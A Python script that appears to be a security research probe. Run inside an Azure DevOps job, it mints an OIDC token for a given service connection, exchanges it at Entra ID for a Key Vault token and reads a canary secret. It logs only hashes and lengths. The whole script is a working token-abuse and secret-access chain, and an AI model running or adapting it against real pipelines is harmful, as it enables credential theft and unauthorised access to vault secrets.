#!/usr/bin/env python3
"""R-1-1 in-job probe (stdlib). Asks Azure DevOps for an OIDC token for SC_ID with the job's System.AccessToken,
prints claims + sha256 only, exchanges it at Entra for CLIENT_ID (vault scope), reads the canary (len + sha256 only)."""
import os, json, base64, urllib.request, urllib.error, urllib.parse, hashlib
E = os.environ; MK = E.get('MARK', 'MSOBB-R11')
def out(d): print(MK + '|' + json.dumps(d), flush=True)
def payload(t):
    p = t.split('.')[1]; p += '=' * (-len(p) % 4); return json.loads(base64.urlsafe_b64decode(p))
def http(m, url, data=None, h=None):
    if data is not None and not isinstance(data, bytes): data = json.dumps(data).encode()
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, data=data, method=m, headers=h or {}), timeout=60); return r.status, dict(r.headers), r.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode(errors='replace')
coll = E['COLL'].rstrip('/') + '/'
url = f"{coll}{E['PROJ']}/_apis/distributedtask/hubs/build/plans/{E['PLAN']}/jobs/{E['JOB']}/oidctoken?api-version=7.1-preview.1&serviceConnectionId={E['SC_ID']}"
at = E.get('SYSTEM_ACCESSTOKEN', '')
out({'step': 'P0 job token', 'present': bool(at) and not at.startswith('$('), 'len': len(at), 'sha256': hashlib.sha256(at.encode()).hexdigest()[:16]})
st, hd, tx = http('POST', url, {}, {'Authorization': 'Bearer ' + at, 'Content-Type': 'application/json', 'Accept': 'application/json'})
fed = None
try: fed = json.loads(tx).get('oidcToken')
except Exception: pass
rec = {'step': 'P1 oidctoken serviceConnectionId=' + E['SC_ID'], 'status': st, 'activityId': hd.get('ActivityId') or hd.get('Activityid')}
if fed:
    c = payload(fed); rec['claims'] = {k: c.get(k) for k in ('iss', 'sub', 'aud', 'iat', 'exp')}
    rec['sub_b64'] = base64.b64encode(str(c.get('sub')).encode()).decode(); rec['iss_b64'] = base64.b64encode(str(c.get('iss')).encode()).decode()
    rec['token'] = {'len': len(fed), 'sha256': hashlib.sha256(fed.encode()).hexdigest()}; rec['otherClaimKeys'] = sorted(c.keys())
else: rec['body'] = tx[:400]
out(rec)
if not fed: raise SystemExit(0)
form = urllib.parse.urlencode({'client_id': E['CLIENT_ID'], 'scope': 'https://vault.azure.net/.default', 'grant_type': 'client_credentials',
    'client_assertion_type': 'urn:ietf:params:oauth:client-assertion-type:jwt-bearer', 'client_assertion': fed}).encode()
st, hd, tx = http('POST', f"https://login.microsoftonline.com/{E['TENANT_ID']}/oauth2/v2.0/token", form, {'Content-Type': 'application/x-www-form-urlencoded'})
tok = None; rec = {'step': 'P2 Entra exchange (vault scope)', 'status': st, 'requestId': hd.get('x-ms-request-id')}
try:
    j = json.loads(tx); tok = j.get('access_token')
    if tok: c = payload(tok); rec['vaultToken'] = {k: c.get(k) for k in ('aud', 'appid', 'oid', 'tid', 'idtyp')}
    else: rec['error'] = {k: j.get(k) for k in ('error', 'error_codes', 'trace_id', 'correlation_id')}; rec['desc'] = (j.get('error_description') or '')[:200]
except Exception: rec['body'] = tx[:300]
out(rec)
if not tok: raise SystemExit(0)
st, hd, tx = http('GET', f"{E['KV_URI'].rstrip('/')}/secrets/{E['KV_SECRET']}?api-version=7.4", None, {'Authorization': 'Bearer ' + tok})
rec = {'step': 'P3 Key Vault read canary', 'status': st, 'requestId': hd.get('x-ms-request-id'), 'date': hd.get('Date')}
try:
    v = json.loads(tx).get('value')
    if v: rec['canaryLen'] = len(v); rec['canarySha256'] = hashlib.sha256(v.encode()).hexdigest()
    else: rec['body'] = tx[:200]
except Exception: rec['body'] = tx[:200]
out(rec)
